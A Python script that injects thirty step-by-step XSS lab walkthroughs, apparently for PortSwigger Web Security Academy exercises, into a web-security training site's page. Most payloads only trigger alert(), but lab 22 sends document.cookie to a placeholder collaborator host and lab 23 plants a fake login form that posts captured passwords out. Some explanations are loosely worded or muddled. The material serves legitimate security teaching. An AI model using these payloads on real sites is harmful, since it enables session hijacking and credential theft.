import re
import json

file_path = 'd:/Test - UI/wapt-platform/src/app/learning/[topic]/page.js'
with open(file_path, 'r', encoding='utf-8') as f:
    content = f.read()

# Define the new spoon-fed labs data
new_labs_str = """    labs: [
      {
        id: 'lab-1',
        title: 'Reflected XSS into HTML context with nothing encoded',
        difficulty: 'Apprentice',
        solution: 'Goal: Execute an `alert()` box using the search bar.\\n\\n**Step 1:** Open the lab. You will see a blog with a search function.\\n**Step 2:** Type a random word like `hello` into the search bar and hit Enter.\\n**Step 3:** Right-click the displayed word `hello` on the page and click "Inspect Element". You will notice it places your exact word inside an `<h1>` tag with no security filters.\\n**Step 4:** Let\\'s give it code instead of a word. Go back to the search bar.\\n**Step 5:** Type the exploit: `<script>alert(1)</script>` and hit Search.\\n**Step 6:** The web server places your script into the page. Your browser executes it, popping an alert box. You solved it!'
      },
      {
        id: 'lab-2',
        title: 'Stored XSS into HTML context with nothing encoded',
        difficulty: 'Apprentice',
        solution: 'Goal: Save malicious code permanently in the comments.\\n\\n**Step 1:** Open the lab. Click "View Post" on any blog article.\\n**Step 2:** Scroll down to the "Leave a comment" section.\\n**Step 3:** Type the exploit exactly into the main Comment box: `<script>alert(1)</script>`\\n**Step 4:** Fill in safely dummy values for Name (`test`), Email (`a@a.com`), and Website (`http://a.com`).\\n**Step 5:** Click "Post Comment" to save it to the server database.\\n**Step 6:** Click "Back to blog". When you view the post, the server automatically loads your saved comment. The browser sees the script tag and executes the alert!'
      },
      {
        id: 'lab-3',
        title: 'DOM XSS in document.write sink using source location.search',
        difficulty: 'Apprentice',
        solution: 'Goal: Break out of a local JavaScript `<img>` tag.\\n\\n**Step 1:** Search for `test`.\\n**Step 2:** Inspect the page code (CTRL+F for "test"). Notice your word is placed inside an `<img>` tag\\'s source attribute: `<img src="...=test">`.\\n**Step 3:** Look above it. A script uses `document.write` to dynamically draw this image based on your search.\\n**Step 4:** Go to the search bar. We must close the image tag early, then add our script.\\n**Step 5:** Type exactly: `"><script>alert(1)</script>` and click Search.\\n**Step 6:** The javascript creates `<img src="...="><script>alert(1)</script>">`. Our script runs purely locally!'
      },
      {
        id: 'lab-4',
        title: 'DOM XSS in innerHTML sink using source location.search',
        difficulty: 'Apprentice',
        solution: 'Goal: Trigger code via an image error since standard scripts are blocked.\\n\\n**Step 1:** Search for `test`.\\n**Step 2:** Inspect the text on screen. It is injected into an empty `<span>` using `innerHTML`.\\n**Step 3:** Browsers refuse to execute `<script>` tags injected via `innerHTML`. We must use HTML Event Handlers.\\n**Step 4:** Go to the search bar.\\n**Step 5:** Type exactly: `<img src=1 onerror=alert(1)>` and search.\\n**Step 6:** The browser injects the image element and tries to load image `1`. It fails, instantly triggering the `onerror` event, which executes your alert.'
      },
      {
        id: 'lab-5',
        title: 'DOM XSS in jQuery anchor href attribute sink using location.search',
        difficulty: 'Apprentice',
        solution: 'Goal: Hijack the destination of a jQuery-generated back button.\\n\\n**Step 1:** Click the "Submit feedback" link at the top.\\n**Step 2:** Look at your main URL bar. It ends with `?returnPath=/`.\\n**Step 3:** Inspect the "Back" button code at the bottom. A jQuery script extracts `returnPath` and dumps it into the button\\'s `href` attribute.\\n**Step 4:** Go to your browser\\'s main URL bar. We want the button to execute javascript instead of linking a page.\\n**Step 5:** Change the end of the URL strictly to: `?returnPath=javascript:alert(document.cookie)` and hit Enter.\\n**Step 6:** Click the "Back" button on the webpage. It executes the protocol!'
      },
      {
        id: 'lab-6',
        title: 'DOM XSS in jQuery selector sink using a hashchange event',
        difficulty: 'Apprentice',
        solution: 'Goal: Use an Exploit Server to forcefully inject code into a `#hash` tracking script.\\n\\n**Step 1:** Inspect the blog source. jQuery uses `hashchange` to blindly execute html found in the URL hashtag.\\n**Step 2:** Click "Go to exploit server".\\n**Step 3:** In the Body, paste an iframe that loads the blog, and then forcefully changes its hashtag when it finishes loading.\\n**Step 4:** Payload: `<iframe src="https://YOUR-LAB-ID.web-security-academy.net/#" onload="this.src+=\\'<img src=x onerror=alert(1)>\\'"></iframe>`\\n**Step 5:** Be sure to copy-paste your exact lab URL prefix where it says YOUR-LAB-ID.\\n**Step 6:** Click "Deliver exploit to victim". The victim arrives, the hash updates, and they are pawned!'
      },
      {
        id: 'lab-7',
        title: 'Reflected XSS into attribute with angle brackets HTML-encoded',
        difficulty: 'Practitioner',
        solution: 'Goal: Break out of a text box variable using double quotes.\\n\\n**Step 1:** Search for `test` and inspect the search box itself.\\n**Step 2:** Notice your word is injected completely inside the `value="test"` property. Standard tags `<>` are securely blocked by the firewall.\\n**Step 3:** To run code, we just close the developer\\'s double quotes, and inject a mouse hover event.\\n**Step 4:** Go to the search bar and type: `" onmouseover="alert(1)`\\n**Step 5:** Search it. The code is rewritten as `value="" onmouseover="alert(1)"`.\\n**Step 6:** Don\\'t click anything! Move your mouse and hover directly over the search bar to trigger the alert.'
      },
      {
        id: 'lab-8',
        title: 'Stored XSS into anchor href attribute with double quotes HTML-encoded',
        difficulty: 'Practitioner',
        solution: 'Goal: Inject a `javascript:` protocol directly into a comment link.\\n\\n**Step 1:** Click into a blog post to leave a comment.\\n**Step 2:** Notice that submitting a standard URL in the "Website" field turns your Name into a clickable blue hyperlink.\\n**Step 3:** Both double quotes and `<>` are blocked by the firewall.\\n**Step 4:** Leave a new comment. Leave name, email, and comment normal.\\n**Step 5:** In the **Website** text field, type exactly: `javascript:alert(1)`\\n**Step 6:** Submit. Click your hyperlinked name on the posted comment. This executes the protocol safely bypassing all symbol firewalls.'
      },
      {
        id: 'lab-9',
        title: 'Reflected XSS into a JavaScript string with angle brackets HTML encoded',
        difficulty: 'Practitioner',
        solution: 'Goal: Use mathematical subtraction to execute an injected function inside a variable.\\n\\n**Step 1:** Search for `test`. View Page Source and search for `test`.\\n**Step 2:** You are trapped securely inside a string variable: `var searchTerms = \\'test\\';`\\n**Step 3:** If we type a single quote `\\'`, we break the string. If we use a minus sign `-`, the engine calculates it.\\n**Step 4:** Search exactly: `\\'-alert(1)-\\'`\\n**Step 5:** The code becomes `var searchTerms = \\'\\' - alert(1) - \\'\\';`\\n**Step 6:** The javascript engine mathematically evaluates the alert box instantly.'
      },
      {
        id: 'lab-10',
        title: 'DOM XSS inside a select element',
        difficulty: 'Practitioner',
        solution: 'Goal: Prematurely close a dropdown tag so an image error can render.\\n\\n**Step 1:** View a product. Inspect the "Check stock" dropdown. It injects the URL parameter `storeId` directly into an `<option>` element.\\n**Step 2:** `<img>` tags strictly cannot render or execute while inside a `<select>` dropdown structure.\\n**Step 3:** Go to your browser\\'s main URL bar. At the very end, change `storeId=London` to our payload.\\n**Step 4:** Payload: `storeId="></select><img src=1 onerror=alert(1)>`\\n**Step 5:** Hit Enter. The code shuts the dropdown early and drops the image on the open HTML layout to execute.'
      },
      {
        id: 'lab-11',
        title: 'DOM XSS in AngularJS expression',
        difficulty: 'Practitioner',
        solution: 'Goal: Pass code through AngularJS brackets `{{ }}` to execute javascript constructor exploits.\\n\\n**Step 1:** Search `test`. View source. Notice `<body ng-app>` indicating the presence of the AngularJS framework. \\n**Step 2:** Angular mathematically executes functions safely placed between curly braces.\\n**Step 3:** We will leverage a complex constructor trick to break Angular\\'s secure sandbox entirely.\\n**Step 4:** In the search bar, type exactly: `{{$on.constructor("alert(1)")()}}`\\n**Step 5:** Click search. Angular processes the brackets and executes the base string constructor function, firing the alert.'
      },
      {
        id: 'lab-12',
        title: 'Reflected DOM XSS',
        difficulty: 'Practitioner',
        solution: 'Goal: Inject into insecurely evaluated JSON data.\\n\\n**Step 1:** Inspect the Network tab while searching for `test`. A JSON file replies `{"searchTerm":"test"}`.\\n**Step 2:** The file `searchResults.js` evaluates this JSON using the dangerously insecure `eval()` method.\\n**Step 3:** Go to the search bar. We need to complete the JSON brackets early and add an alert.\\n**Step 4:** Type exactly: `\\"} ; alert(1); //`\\n**Step 5:** The background script evaluates the prematurely closed object, triggers the alert, and the `//` ignores the developer syntax errors.'
      },
      {
        id: 'lab-13',
        title: 'Stored DOM XSS',
        difficulty: 'Practitioner',
        solution: 'Goal: Exploit a bug in an `escapeHTML` regex function missing quote handling.\\n\\n**Step 1:** Look at `loadCommentsWithVulnerableFunction.js`. They correctly encode `<>` brackets in comments, but they mistakenly insert the website parameter un-encoded into the author `href`!\\n**Step 2:** Actually, their regex only replaces the first instance of braces, or breaks when handling certain symbols.\\n**Step 3:** Leave a comment. Name: `a`, Email: `a@a.com`, Comment: `a`.\\n**Step 4:** Website field payload: `" id=x><img src=x onerror=alert(1)>`\\n**Step 5:** Look at your posted comment. It forces the image tag to build, creating a Stored DOM XSS.'
      },
      {
        id: 'lab-14',
        title: 'Reflected XSS with most tags blocked',
        difficulty: 'Expert',
        solution: 'Goal: Use an exploit server and a `<body>` tag to bypass a WAF.\\n\\n**Step 1:** Almost everything is blocked. Intruder reveals the `<body>` tag and the `onresize` event are strangely allowed!\\n**Step 2:** We can\\'t force a user to manually resize their screen. We must automate it.\\n**Step 3:** Go to Exploit Server.\\n**Step 4:** In Body, write: `<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width=\\'100px\\'></iframe>`\\n**Step 5:** The `onload` script viciously resizes the iframe 1 millisecond after loading the poisoned `body` tag, forcing the `onresize` event instantly.'
      },
      {
        id: 'lab-15',
        title: 'Reflected XSS, all tags blocked except custom ones',
        difficulty: 'Practitioner',
        solution: 'Goal: Create a made-up HTML tag and force the browser to focus on it.\\n\\n**Step 1:** The firewall blocks all standard elements, but forgets to block completely made up names like `<faketag>`.\\n**Step 2:** In the search, verify what your tag looks like: `<xss id=x onfocus=alert(document.cookie) tabindex=1>`.\\n**Step 3:** We must force a user to trigger `onfocus`. We do this via URL anchors.\\n**Step 4:** Go to Exploit server. In body: `<script>location = "https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29+tabindex%3D1%3E#x";</script>`\\n**Step 5:** The `#x` violently scrolls and focuses the fake element automatically upon visit.'
      },
      {
        id: 'lab-16',
        title: 'Reflected XSS with SVG markup allowed',
        difficulty: 'Practitioner',
        solution: 'Goal: Execute code strictly using SVG animation tags.\\n\\n**Step 1:** `<script>` is blocked, but SVG vector assets are allowed.\\n**Step 2:** `<animatetransform>` tags manipulate SVG graphics dynamically, and the `onbegin` property executes immediately.\\n**Step 3:** In the search bar type precisely: `"><svg><animatetransform onbegin=alert(1)>`\\n**Step 4:** The browser draws the canvas, and when the animation starts automatically, the alert pops.'
      },
      {
        id: 'lab-17',
        title: 'Reflected XSS with escaped quotes',
        difficulty: 'Advanced',
        solution: 'Goal: Overwhelm server-side escaping logic with literal backslashes.\\n\\n**Step 1:** Search for `test`. Look at source: `escape(\\'test\\')`.\\n**Step 2:** If you use a single quote `\\'`, the server adds a backslash `\\\\\\'` to neutralize it entirely.\\n**Step 3:** If you submit your own backslash `\\\\`, the server might escape it to `\\\\\\\\`, completing a literal backslash string and leaving the quote unprotected!\\n**Step 4:** Inject exactly this in the search: `\\\\\\'-alert(1)//`\\n**Step 5:** The server converts it to `escape(\\'\\\\\\\\\\\\\\'-alert(1)//\\')`. The double backslash prevents the quote from being neutralized, and the math function executes.'
      },
      {
        id: 'lab-18',
        title: 'Stored XSS with various blocked tags',
        difficulty: 'Practitioner',
        solution: 'Goal: Store a focusable payload and direct the victim using URL hashes.\\n\\n**Step 1:** Leave a comment. In the main comment box, build a hyperlink: `<a id=author href="http://fake.com" onfocus="alert(document.cookie)" tabindex="1">Click</a>`.\\n**Step 2:** Submit with dummy Name, Email, Website.\\n**Step 3:** Go to the Exploit server. \\n**Step 4:** We will redirect the victim to the specific blog `postId` containing your comment, ending with the hashtag.\\n**Step 5:** In Body: `<script>location=\\'https://YOUR-LAB-ID.web-security-academy.net/post?postId=YOUR-POST-NUM#author\\'</script>`\\n**Step 6:** Click Deliver to Victim.'
      },
      {
        id: 'lab-19',
        title: 'Reflected XSS in canonical link tag',
        difficulty: 'Practitioner',
        solution: 'Goal: Use keyboard shortcuts to execute an invisible link.\\n\\n**Step 1:** Your URL parameters are injected directly into a fully hidden `<link>` tag.\\n**Step 2:** Add this exactly to the end of the home page URL: `/?%27accesskey=%27x%27onclick=%27alert(1)`\\n**Step 3:** Review source: `<link rel="canonical"... accesskey=x onclick=alert(1)>`.\\n**Step 4:** We cannot manually click this with a mouse.\\n**Step 5:** Press your OS global string shortcut (Windows: `ALT + SHIFT + X`, Mac: `CTRL + ALT + X`). \\n**Step 6:** This acts as an invisible system-wide click, executing the payload.'
      },
      {
        id: 'lab-20',
        title: 'Reflected XSS into a JavaScript string with escaped backslash',
        difficulty: 'Practitioner',
        solution: 'Goal: Subvert the entire JavaScript compilation engine entirely via HTML.\\n\\n**Step 1:** The server relentlessly escapes everything (`\\'`, `"`, `\\\\`) inside the string.\\n**Step 2:** HTML parsing happens *before* JavaScript parsing.\\n**Step 3:** If you submit `</script>`, the HTML engine instantly shreds the active script block regardless of string syntax.\\n**Step 4:** Search exactly: `</script><script>alert(1)</script>`\\n**Step 5:** The script block closes immediately, completely ignoring the syntax errors left behind, and smoothly runs your new script block.'
      },
      {
        id: 'lab-21',
        title: 'Reflected XSS into a template literal',
        difficulty: 'Practitioner',
        solution: 'Goal: Exploit native Template Interpolation instead of escaping strings.\\n\\n**Step 1:** Your input is trapped inside backticks.\\n**Step 2:** Backticks are ECMAScript literals. If you type `${math}`, the browser organically computes the maths inside the string without breaking anything.\\n**Step 3:** Go to search and type: `${alert(1)}`\\n**Step 4:** Hit Search.\\n**Step 5:** The language directly evaluates your function to inject the answer inside the string text, bypassing the WAF effortlessly.'
      },
      {
        id: 'lab-22',
        title: 'Exploiting XSS to steal cookies',
        difficulty: 'Practitioner',
        solution: 'Goal: Weaponize XSS by sending stolen `document.cookie` tokens to a server under your control.\\n\\n**Step 1:** Open Burp Collaborator to obtain a designated listening URL.\\n**Step 2:** In the blog comment section, write a web request script in the main comment box.\\n**Step 3:** Type exactly: `<script>fetch(\\'https://YOUR-BURP-URL.net?cookie=\\' + document.cookie)</script>`\\n**Step 4:** Post the comment. The automated Administrator bot reviews your comment instantly on page refresh.\\n**Step 5:** Check Burp Collaborator. Click "Poll now". Retrieve the `session=` admin string from the HTTP request.\\n**Step 6:** In Developer Tools (Application -> Cookies), swap your session token for the Admin\\'s token and refresh!'
      },
      {
        id: 'lab-23',
        title: 'Exploiting XSS to capture passwords',
        difficulty: 'Practitioner',
        solution: 'Goal: Steal passwords directly using Autofill bugs.\\n\\n**Step 1:** The administrator has HttpOnly cookies, denying normal cookie theft. They do, however, possess a Password Manager algorithm.\\n**Step 2:** If you inject a fake input form, the Password Manager lazily auto-fills the admin details natively.\\n**Step 3:** Comment: `<input name=username id=username><input type=password name=password onchange="if(this.value.length)fetch(\\'https://YOUR-BURP-URL\\',{method:\\'POST\\',mode:\\'no-cors\\',body:username.value+\\':\\'+this.value});">`\\n**Step 4:** Submit. This injects the trap. \\n**Step 5:** The manager autofills the password, instantaneously triggering `onchange`, dispatching the plaintext credentials straight to your Burp logger.'
      },
      {
        id: 'lab-24',
        title: 'Exploiting XSS to perform CSRF',
        difficulty: 'Practitioner',
        solution: 'Goal: Remotely hijack an administrative account using synchronous HTTP requests.\\n\\n**Step 1:** We want to secretly change the bot administrator\\'s recovery email.\\n**Step 2:** We utilize an XHR request logic directly in a comment.\\n**Step 3:** The payload sends a GET to `/my-account`, maliciously steals the anti-CSRF token dynamically using regex, and immediately dispatches a POST to `/my-account/change-email`.\\n**Step 4:** Use standard boilerplate JS XHR payloads inside a `<script>` tag in the comments.\\n**Step 5:** The moment the bot observes the page, its email is overwritten irreversibly in milliseconds.'
      },
      {
        id: 'lab-25',
        title: 'Reflected XSS with event handlers and href blocked',
        difficulty: 'Expert',
        solution: 'Goal: Defeat draconian filtering via dynamic animation attribution.\\n\\n**Step 1:** The WAF completely obliterates event handlers (`onload`) and attributes like `href`.\\n**Step 2:** It permits `<svg>`, `<a>`, and `<animate>`.\\n**Step 3:** Since we cannot use `href`, let\\'s use the `animate` tag to programmatically BUILD an `href` inside a standard `<a>` element locally on the client.\\n**Step 4:** Type in search exactly: `<svg><a><animate attributeName="href" values="javascript:alert(1)"></animate><text x="20" y="20">Click here!</text></a></svg>`\\n**Step 5:** Click search. Manually click the generated SVG text to circumvent the firewall fully.'
      },
      {
        id: 'lab-26',
        title: 'Reflected XSS in a JavaScript URI',
        difficulty: 'Advanced',
        solution: 'Goal: Inject raw protocol payloads without depending on injection syntax.\\n\\n**Step 1:** The developer incorrectly inserts raw URL parameters strictly into an existing `href=" "` navigation link.\\n**Step 2:** Because we are natively inside `href=""`, tags provide absolutely zero utility.\\n**Step 3:** Appending `javascript:alert(1)` automatically forces the execution. \\n**Step 4:** Visit the URL `?url=javascript:alert(1)`\\n**Step 5:** Click the vulnerable navigational button on the page. The alert triggers dynamically.'
      },
      {
        id: 'lab-27',
        title: 'DOM XSS in document.write inside a JS string',
        difficulty: 'Advanced',
        solution: 'Goal: Break JS variable architecture to cleanly exit parsing context.\\n\\n**Step 1:** Search term: `test`.\\n**Step 2:** It drops into `document.write(\\'<img src="\\' + \\'test\\' + \\'">\\');`.\\n**Step 3:** We merely terminate the quotation and implement mathematical subtraction.\\n**Step 4:** Inject exactly: `\\'-alert(1)-\\'`\\n**Step 5:** This translates inside the engine to string concatenation interruptions, firing the `alert` command directly during compilation.'
      },
      {
        id: 'lab-28',
        title: 'Reflected XSS into a template literal server bypass',
        difficulty: 'Advanced',
        solution: 'Goal: Exploit literal interpolation by using an Exploit Server redirection string.\\n\\n**Step 1:** Identical backend vulnerability as lab 21 utilizing `${...}` syntax.\\n**Step 2:** The solution requires external triggering using a server module rather than direct console manipulation.\\n**Step 3:** Open Exploit Server.\\n**Step 4:** Write Exploit Body: `<script>location=\\'https://YOUR-LAB-ID.web-security-academy.net/?search=${alert(1)}\\'</script>`\\n**Step 5:** Send to victim for swift backtick execution.'
      },
      {
        id: 'lab-29',
        title: 'DOM XSS in jQuery selector window payload',
        difficulty: 'Advanced',
        solution: 'Goal: Violently manipulate window loading schedules.\\n\\n**Step 1:** Utilize the Exploit Server module.\\n**Step 2:** Old jQuery evaluates HTML strings in selector fields. \\n**Step 3:** Exploit Body: `<iframe src="https://YOUR-LAB-ID.web-security-academy.net/#" onload="this.src+=\\'<img src=x onerror=alert(1)>\\'"></iframe>`\\n**Step 4:** The trick is using `this.src+=` entirely rather than `window.location`. This triggers an organic hashchange operation bypassing normal synchronous browser verification limits.'
      },
      {
        id: 'lab-30',
        title: 'Reflected XSS in a JavaScript URL with some characters blocked',
        difficulty: 'Expert',
        solution: 'Goal: Defeat strict WAF parenthesis/bracket bans.\\n\\n**Step 1:** WAF prohibits `()` meaning standard `alert(1)` will indefinitely fail.\\n**Step 2:** We utilize ECMAScript native error exceptions `throw` to maneuver strings cleanly into global functions avoiding parenthesis execution syntax entirely!\\n**Step 3:** Inject directly into vulnerable parameter: `javascript:throw onerror=alert,\\'1337\\'`\\n**Step 4:** The browser intercepts the thrown exception, reads our custom string, leverages the `onerror` assignment, and dynamically routes the execution internally.'
      }
    ]"""

# Substitute the original labs with strings using string split
# Since we know labs is the only array under the xss topic inside this file.
import re
new_content, count = re.subn(r'    labs: \[\n.*?(?=\n    \]\n  \}\n\};\n)', new_labs_str.replace('\\\\', '\\'), content, flags=re.DOTALL)

with open(file_path, 'w', encoding='utf-8') as f:
    f.write(new_content)
print(f"Updated {count} occurrences.")
